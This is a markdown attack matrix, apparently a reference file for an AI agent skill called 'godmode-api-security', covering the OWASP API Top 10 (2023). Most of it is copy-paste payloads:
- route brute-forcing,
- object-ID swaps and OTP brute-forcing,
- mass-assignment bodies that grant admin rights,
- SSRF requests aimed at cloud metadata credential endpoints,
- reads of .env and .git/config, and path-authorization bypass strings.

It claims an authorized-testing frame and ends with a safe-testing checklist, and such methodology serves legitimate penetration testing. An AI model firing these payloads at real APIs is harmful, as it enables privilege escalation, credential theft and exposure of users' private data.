# API Security Arsenal — `godmode-api-security`

Exhaustive, copy-paste **OWASP API Top 10 (2023) test matrix**. Authorized testing only — two planted accounts and canary objects, never real customer records. `SKILL.md` carries the methodology and curated picks; this file is the per-risk long tail.

Legend: `{A}`/`{B}` = owner vs. attacker identity; `{A_id}` = an object A owns; replace placeholders. Prefer planted/canary objects.

---

## 0. Surface & spec discovery

```bash
# Spec / docs / schema locations — probe methodically
for p in openapi.json openapi.yaml swagger.json swagger.yaml v2/api-docs v3/api-docs \
         api-docs api/swagger.json swagger-ui.html swagger/index.html docs redoc rapidoc \
         graphql graphql/schema.json .well-known/openapi .well-known/security.txt \
         actuator actuator/mappings metrics health info; do
  curl -sk -o /dev/null -w "%{http_code} %{url_effective}\n" "https://api.target.tld/$p"
done

# Parse an OpenAPI spec into a method+path request set
jq -r '.paths | to_entries[] | .key as $p | .value
       | to_entries[] | "\(.key|ascii_upcase) \($p)"' openapi.json
# Pull every declared parameter + request-body property (names feed mass-assignment)
jq -r '.paths[][]?.parameters[]?.name' openapi.json | sort -u
jq -r '.components.schemas[]?.properties | keys[]?' openapi.json | sort -u

# Brute the routes the spec hides (kiterunner replays real route schemas)
kr scan https://api.target.tld -w routes-large.kite -x 10 -j 100 -H "Authorization: Bearer $TOKEN"
kr scan https://api.target.tld -A apiroutes-240528 --ignore-length=1053
kr brute https://api.target.tld -w api-wordlist.txt

# Hidden params on a known endpoint
arjun -u "https://api.target.tld/v1/users/me" -m JSON -H "Authorization: Bearer $TOKEN"
# JS/mobile source for base URLs, versioned paths, embedded keys
#   linkfinder / jsluice / xnLinkFinder on JS bundles; apktool + grep for /api/ v1 v2 in APKs
```

---

## 1. API1:2023 — Broken Object Level Authorization (BOLA)

The ID-position × verb × identity sweep. A 200 returning **the victim's** data is the finding (a 200 returning your own data = server ignored the swap, not a bug).

```http
# verb sweep on one object, attacker token
GET    /api/v1/orders/{A_id}     Authorization: Bearer {B}
PUT    /api/v1/orders/{A_id}     Authorization: Bearer {B}   {"note":"x"}
PATCH  /api/v1/orders/{A_id}     Authorization: Bearer {B}   {"note":"x"}
DELETE /api/v1/orders/{A_id}     Authorization: Bearer {B}
# nested / sibling objects (often unguarded even when the parent is checked)
GET /api/v1/orders/{A_id}/items/{item_id}      /api/v1/users/{A_id}/documents/{doc_id}
# ID in alternate positions a prefix-based gateway misses
X-Account-Id: {A_id}    X-User-Id: {A_id}    ?account_id={A_id}&id={A_id}
{"id":"{A_id}"}         {"id":{A_id}}         {"id":["{A_id}"]}         {"ids":[{A_id}]}
# wrapping / parameter pollution to dodge an ownership check
?id={B_own}&id={A_id}   {"id":{B_own},"id":{A_id}}   /orders/{A_id}%00   /orders/{A_id}.json
# GUID/UUID "unguessable" IDs are NOT a fix — harvest them from:
#   list/search endpoints, ?include=/?expand=, export/CSV, referral links,
#   GraphQL node IDs, error messages, Location headers, websocket frames
```

Decision tree: `403/404` on GET → try other verbs and positions; `404` everywhere → well-built APIs 404 unauthorized objects to hide existence, so confirm via verbs/positions before concluding safe.

---

## 2. API2:2023 — Broken Authentication

Attack the token lifecycle, not just `/login`.

```http
# brute / stuffing targets with weak-or-absent lockout
POST /api/v1/auth/login            POST /api/v1/auth/otp/verify
POST /api/v1/password/reset        POST /api/v1/auth/refresh
# the 6-digit OTP space is 10^6; no lockout → batch/alias brute (see godmode-api-abuse)
{"user":"victim@test","otp":"000000"}
# token hygiene flaws to test
#  - JWT: alg=none, weak HMAC secret, kid path traversal, jku/x5u injection  → godmode-jwt
#  - API key in URL (logged in referrer/proxy), long-lived token, no rotation on pw change
#  - reset token: predictable, reflected in response, reusable (not single-use), no expiry
#  - session not invalidated on logout / password change
# OAuth / SSO
#  - open redirect_uri, missing/replayable state, no PKCE, token-audience confusion,
#    authorization-code injection, implicit-flow token leak via Referer
```

---

## 3. API3:2023 — BOPLA (mass assignment + excessive data exposure)

### Mass assignment — write properties you shouldn't

```http
PATCH /api/v1/users/me       # add fields the UI never sends
{"displayName":"x","role":"admin","roles":["admin"],"isAdmin":true,"is_staff":true,
 "is_superuser":true,"admin":true,"verified":true,"email_verified":true,"approved":true,
 "active":true,"status":"paid","plan":"enterprise","balance":999999,"credit":999999,
 "account_id":1,"org_id":1,"tenant":"victim","user_id":1,"owner":{"id":1},
 "id":1,"_id":1,"pk":1,"uuid":"<victim-uuid>","created_by":1}
```

Framework-specific sinks (why it happens):

```text
Rails          model.update(params[:user])  without strong params / attr_accessible
Django/DRF     ModelForm / ModelSerializer with fields='__all__'
Spring         @ModelAttribute / data binding without @InitBinder allowlist
Node/Mongoose  Model.create(req.body) / findOneAndUpdate(req.body, {upsert:true})
Laravel        Model::create($request->all()) with $guarded = []
Sequelize/Prisma  create({data: req.body}) ; upsert can overwrite cross-tenant rows
```

Always **re-GET the object** to confirm the field actually changed — servers often silently drop unknown keys (false positive).

### Excessive data exposure — read properties you shouldn't

```http
# diff the full API object vs. what the UI renders
GET /api/v1/users/me        # returns passwordHash, ssn, mfaSecret, internal flags?
GET /api/v1/users?limit=50  # list endpoint leaking every user's email/phone/PII?
GET /api/v1/orders/{id}?expand=user,payment   # over-expansion leaks related PII
# GraphQL: request fields the UI never asks for (introspect the type first)
```

---

## 4. API4:2023 — Unrestricted Resource Consumption

Measure the *missing control*, don't DoS.

```http
GET /api/v1/items?limit=1000000           # no upper bound on page size
GET /api/v1/items?limit=-1   ?limit=0      # off-by-one / all-rows
GET /api/v1/report?expand=a.b.c.d.e.f      # expensive recursive include graph
POST /api/v1/search {"query":"*","depth":99}
# costly ops with no per-endpoint limit: search, export, PDF render, email/SMS send,
#   image resize, ZIP, regex-on-user-input (ReDoS), file upload with no size cap
# GraphQL: deeply nested query / alias overloading / batched array (→ godmode-api-abuse)
```

Confirm with one oversized response or a short burst (e.g. 100 rapid requests all 200), then stop.

---

## 5. API5:2023 — Broken Function Level Authorization (BFLA)

Wrong *function* (vs. BOLA's wrong object). Low-priv principal reaches an admin action.

```http
GET    /api/v1/admin/users                 Authorization: Bearer {lowpriv}
POST   /api/v1/admin/users/{id}/ban        Authorization: Bearer {lowpriv}
DELETE /api/v1/admin/users/{id}            PUT /api/v1/users/{id}/role {"role":"admin"}
POST   /api/v1/internal/jobs/run           /api/v1/debug/impersonate {"user":{id}}
# method swap: GET-protected but POST/PUT/DELETE open; HEAD/OPTIONS leaks
# path variants a prefix-based authz misses:
/api/v1/admin/..;/users   /API/v1/admin/users   /api/v1/%61dmin/users   /api//v1/admin/users
```

Guess admin verbs by symmetry with user verbs (`GET /orders` → `GET /admin/orders`).

---

## 6. API6:2023 — Unrestricted Access to Sensitive Business Flows

Ask: *what if I run this legitimate flow 10,000×/min with no CAPTCHA, device check, or per-account cap?* Full tradecraft in `godmode-api-abuse`. Flows to model: bulk purchase/scalping, mass signup, promo-code draining, vote/review spam, referral-credit farming, seat/ticket hoarding.

---

## 7. API7:2023 — Server-Side Request Forgery

Any field the server fetches is a sink: webhooks, `imageUrl`, `callbackUrl`, `avatarUrl`, PDF/HTML render source, SSO/OIDC metadata URL, `import from URL`, SSRF-via-XML/SVG.

```http
{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}   # AWS IMDSv1
{"url":"http://169.254.169.254/latest/api/token"}                             # IMDSv2 (PUT)
{"imageUrl":"http://metadata.google.internal/computeMetadata/v1/"}            # GCP (+header)
{"url":"http://169.254.169.254/metadata/instance?api-version=2021-02-01"}     # Azure (+header)
{"callbackUrl":"http://127.0.0.1:6379/"}   {"url":"http://[::1]:8080/admin"}  # internal svc
{"url":"https://<id>.oast.site/"}          # blind: confirm the fetch via OAST
# filter bypass: decimal/octal/hex IP, DNS rebind, redirect, 0.0.0.0, enclosed-alphanumeric
```

Full methodology in `godmode-ssrf`.

---

## 8. API8:2023 — Security Misconfiguration

```bash
# CORS: reflected origin + credentials = cross-origin read
curl -sk -H "Origin: https://evil.tld" -I https://api.target.tld/v1/me | grep -i access-control
# Spring Boot actuator leaks (unauth)
for a in env health info mappings heapdump threaddump beans configprops loggers; do
  curl -sk -o /dev/null -w "actuator/$a: %{http_code}\n" "https://api.target.tld/actuator/$a"; done
# verbose errors (framework/version/stack), debug endpoints, missing TLS/HSTS,
#   default creds on mgmt ports, exposed .git/.env/.DS_Store, directory listing,
#   missing security headers, HTTP methods (TRACE/PUT), GraphQL introspection left on
curl -sk https://api.target.tld/.git/config    https://api.target.tld/.env
```

---

## 9. API9:2023 — Improper Inventory Management

```bash
# version rollback: current v3 — do older versions answer with weaker controls?
for v in v1 v2 v3 v4 beta alpha internal mobile legacy old test; do
  curl -sk -o /dev/null -w "$v: %{http_code}\n" \
    "https://api.target.tld/$v/users/me" -H "Authorization: Bearer $TOKEN"; done
# non-prod hosts (skip new controls): api-staging/-dev/-uat/-qa, api2, legacy.* — see godmode-asset-discovery
# Accept-header / content-type versioning
curl -sk -H "Accept: application/vnd.api+json;version=1" https://api.target.tld/users/me
```

---

## 10. API10:2023 — Unsafe Consumption of APIs

The target trusts an upstream/third-party API. Look for data paths *you* can influence: a redirect you control that the target follows, a partner webhook you can forge, a dependency response you can poison. The target may process it without validation → injection, SSRF chains, data poisoning.

---

## 11. gRPC specifics

```bash
grpcurl api.target.tld:443 list                                    # TLS (default) + reflection → enumerate
grpcurl api.target.tld:443 describe package.Service
grpcurl -d '{"id":1007}' api.target.tld:443 package.Service/GetOrder
grpcurl -H "authorization: Bearer $B" -d '{"id":{A_id}}' \
        api.target.tld:443 package.Service/GetOrder                 # BOLA over gRPC
grpcurl -insecure api.target.tld:443 list                           # self-signed cert
grpcurl -plaintext grpc.internal.tld:50051 list                     # cleartext h2c only — never against :443/TLS
# no reflection? supply the .proto, or hit the grpc-web / JSON-transcoding gateway (REST re-expose)
```

BOLA/BFLA/BOPLA all apply — swap identities against `GetX`/`UpdateX`/`AdminX` RPCs exactly as REST.

---

## 12. GraphQL specifics (when the API is/also exposes GraphQL)

```graphql
# introspection dump (if enabled) — gives every type, field, arg
query{__schema{types{name fields{name args{name type{name}}}}}}
# node/global IDs → BOLA references
query{node(id:"T3JkZXI6MTAwNw=="){... on Order{total user{email}}}}
# alias/batch to bypass per-request rate limits (→ godmode-api-abuse)
query{a:verify(code:"000000"){ok} b:verify(code:"000001"){ok}}
```

---

## 13. Gateway path-authz bypass set

```text
..;/          /admin/..;/users          # Tomcat/Spring matrix-param path traversal
%2e%2e/       %2e%2e%2f                  # encoded ../
trailing /    /admin/users/             case /Admin/Users   double-slash /admin//users
%2f %5c       unicode/overlong UTF-8     null %00            ;matrix=params
X-HTTP-Method-Override: PUT              X-Original-URL: /admin/users    X-Rewrite-URL:
```

Always confirm the backend actually served the protected resource (not a 200 soft-error).

---

## 14. Safe-PoC checklist

- Two planted accounts (A owner, B attacker) + a canary object created in A.
- Screenshot: owner request, attacker request (different token), identical returned object ID with A's data.
- Excessive exposure: report field names + one masked sample, never a full PII dump.
- Resource/flow: demonstrate the missing control (one oversized response / short burst), don't sustain load.
- Record timestamps + request IDs for blue-team correlation.
